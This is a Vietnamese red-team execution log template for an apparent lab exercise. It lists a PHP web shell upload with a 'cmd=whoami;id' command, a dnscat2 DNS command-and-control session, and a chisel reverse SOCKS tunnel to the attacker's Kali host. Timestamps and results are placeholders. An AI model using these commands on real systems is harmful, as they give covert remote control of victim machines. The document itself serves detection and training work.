# Nhật ký Thực thi Tấn công — Red Team 2 (Vòng [1/2])

* **Người thực hiện:** Thành viên 03
* **Ngày chạy:** `YYYY-MM-DD`
* **Múi giờ đồng bộ với SIEM:** `UTC+7`
* **IP Attacker (Kali):** `192.168.x.x` | **IP Web/Victim:** `192.168.x.z`

| Test ID | PDF # | Kỹ thuật MITRE | Start Time | End Time | Lệnh / Payload / Cấu hình đã chạy | Kết quả phía Red |
| :--- | :---: | :---: | :---: | :---: | :--- | :--- |
| **TS-05** | `#217` | `T1505.003` | `HH:MM:SS` | `HH:MM:SS` | Upload `shell.php`, gửi POST `cmd=whoami;id` | `[Thành công / Thất bại]` |
| **TS-06** | `#218` | `T1071.004` | `HH:MM:SS` | `HH:MM:SS` | `dnscat2` session tới domain `c2.lab.local` (TXT/CNAME queries) | `[Thành công / Thất bại]` |
| **TS-07** | `#220` | `T1572` | `HH:MM:SS` | `HH:MM:SS` | `chisel client <Kali>:8443 R:socks` (Encrypted outbound tunnel) | `[Thành công / Thất bại]` |

## Ghi chú & Biến thể đã thử (nếu có)
* ...
